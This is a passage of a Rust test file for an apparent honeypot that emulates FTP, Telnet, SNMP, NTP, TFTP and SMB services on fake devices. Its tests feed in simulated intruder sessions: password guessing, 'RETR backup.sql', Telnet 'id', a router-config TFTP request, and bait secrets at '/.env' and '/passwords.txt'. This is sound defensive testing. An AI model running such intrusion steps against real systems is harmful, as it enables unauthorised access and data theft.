        "220", "331", "230", "257", "200", "502", "425", "200", "150", "226", "200", "150", "226",
        "550", "550", "230", "221",
    ];
    // The last password is one more try, by someone who is already in.
    assert_eq!(codes[..15], expected[..15]);
    let files = files.await.unwrap();
    assert!(files[0].contains("photos"));
    assert!(files[1].contains(&lab.hub.bait("/passwords.txt").unwrap()));
    let typed = lab.sessions().join("\n");
    assert!(typed.contains("RETR backup.sql"), "{typed}");
    assert!(!typed.contains("secret-word") && !typed.contains(&bait));
}

#[test]
fn ports_of_visitors() {
    for (argument, port) in [
        ("192,168,1,2,200,10", 51_210),
        ("|1|192.168.1.2|51210|", 51_210),
        ("|1|a|b|", 0),
        ("1,2,3,4,5", 0),
        ("1,2,3,4,256,1", 0),
        ("", 0),
    ] {
        assert_eq!(data_port(argument), port, "{argument}");
    }
}

#[tokio::test]
async fn closed_decoys_let_nobody_in() {
    let options = Options {
        open_decoys: false,
        ..Options::default()
    };
    let hub = Arc::new(Hub::new(&options, "/nonexistent/s.json".into()).unwrap());
    let bait = hub.bait("/.env").unwrap();
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let address = listener.local_addr().unwrap();
    let decoy = Arc::new(Decoy::new(&options, None));
    tokio::spawn(serve(listener, Service::Ftp, hub.clone(), decoy));
    let lab = Lab { hub, address };
    let answer = lab
        .talk(format!("PASS {bait}\r\n").repeat(3).as_bytes())
        .await;
    assert_eq!(answer.matches("530").count(), 3);
}

#[tokio::test]
async fn udp_decoys_tell_without_answering() {
    for (service, data, expected) in [
        (
            Service::Snmp,
            b"\x30\x26".as_slice(),
            (Kind::Connection, None, None),
        ),
        (Service::Ntp, b"\0\x01x\0", (Kind::Connection, None, None)),
        (
            Service::Tftp,
            b"\0\x01router<.cfg\0octet\0",
            (Kind::TrapPath, None, Some("router?.cfg".into())),
        ),
        (Service::Tftp, b"\0\x09", (Kind::Connection, None, None)),
    ] {
        let hub = Arc::new(Hub::new(&closed(), "/nonexistent/s.json".into()).unwrap());
        let socket = UdpSocket::bind("127.0.0.1:0").await.unwrap();
        let address = socket.local_addr().unwrap();
        tokio::spawn(serve_udp(socket, service, hub.clone()));
        let lab = Lab { hub, address };
        let client = UdpSocket::bind("127.0.0.1:0").await.unwrap();
        client.send_to(data, address).await.unwrap();
        let answer = timeout(SECOND * 5, client.recv_from(&mut [0; 9])).await;
        assert!(answer.is_err(), "silence");
        assert_eq!(lab.events(), [expected]);
        let off = format!(
            r#"{{"action":"decoy","service":"{}","on":false}}"#,
            service.key()
        );
        lab.hub.command(off.as_bytes(), false);
        client.send_to(b"\0\x02other\0", address).await.unwrap();
        sleep(SECOND * 2).await;
        assert!(lab.events().is_empty());
    }
    let first = listen_udp(Service::Ntp).await.unwrap();
    assert_eq!(first.local_addr().unwrap().port(), 1230);
    assert!(listen_udp(Service::Ntp).await.is_err());
}

#[test]
fn every_profile_is_consistent() {
    let mut seen = std::collections::HashSet::new();
    for name in ["nas", "camera", "printer", "router", "hub"] {
        let options = Options::parse(&format!(r#"{{"profile":"{name}"}}"#)).unwrap();
        let decoy = Decoy::new(&options, None);
        assert!(!decoy.page.contains("{{") && decoy.ssh().starts_with(b"SSH-2.0-"));
        assert!(seen.insert(decoy.host()) && seen.insert(decoy.server()));
    }
}

/// An intruder can also leave at any time once "inside".
#[tokio::test(start_paused = true)]
async fn intruders_leaving_in_the_middle() {
    let ftp = b"USER a\nPASS b\nPASS b\nPASS b\nPWD\nNOOP\nPORT 1,2,3,4,0,1\nLIST\nRETR x\nSTOR a\nPASV\nQUIT\n";
    let telnet = b"a\nb\na\nb\na\nb\nid\nexit\n";
    for (service, input, writes) in [
        (Service::Ftp, ftp.as_slice(), 13),
        (Service::Telnet, telnet, 12),
    ] {
        for allowed in 0..=writes {
            let hub = Hub::new(&Options::default(), "/nonexistent/s.json".into()).unwrap();
            let visit = Visit {
                stream: BufReader::new(Box::new(Fragile {
                    input,
                    writes: allowed,
                })),
                ip: Ipv4Addr::LOCALHOST.into(),
                service,
                hub: Arc::new(hub),
                decoy: Arc::new(Decoy::new(&Options::default(), None)),
                typed: Vec::new(),
            };
            let complete = visit.run().await.is_ok();
            assert_eq!(complete, allowed == writes, "{service:?} {allowed}");
        }
    }
}

#[cfg(target_os = "linux")]
#[tokio::test]
async fn receive_errors_do_not_stop_the_decoy() {
    // A TCP socket in disguise: every read fails.
    let socket = socket2::Socket::new(socket2::Domain::IPV4, socket2::Type::STREAM, None).unwrap();
    socket.set_nonblocking(true).unwrap();
    let socket = UdpSocket::from_std(socket.into()).unwrap();
    let hub = Arc::new(Hub::new(&closed(), "/nonexistent/s.json".into()).unwrap());
    let task = tokio::spawn(serve_udp(socket, Service::Ntp, hub));
    assert!(timeout(SECOND * 30, task).await.is_err(), "still running");
}

#[tokio::test]
async fn windows_shares_give_names() {
    use crate::smb::tests::{names, request, setup};
    let framed = |message: Vec<u8>| [&(message.len() as u32).to_be_bytes()[..], &message].concat();
    for (user, expected) in [("bob", Some("bob")), ("", None)] {
        let lab = lab(Service::Smb, Profile::Nas).await;
        let login = framed(setup(&names(user, "PC-1", true)));
        let all = [framed(request(0, b"")), login, framed(request(9, b""))].concat();
        assert!(lab.talk(&all).await.contains("SMB"));
        let events = lab.events();
        let login = events.iter().find(|e| e.0 == Kind::LoginAttempt);
        assert_eq!(login.map(|e| e.1.as_deref()), expected.map(Some));
        assert!(login.is_none_or(|e| e.2.as_deref() == Some("PC-1")));
    }
    let lab = lab(Service::Smb, Profile::Nas).await;
    assert_eq!(
        lab.talk(b"GET / HTTP/1.1\r\n\r\n").await,
        "",
        "far too long"
    );
    let hello = framed(request(0, b""));
    assert_eq!(
        lab.talk(&hello.repeat(10))
            .await
            .matches("miellat-nas")
            .count(),
        8
    );
}
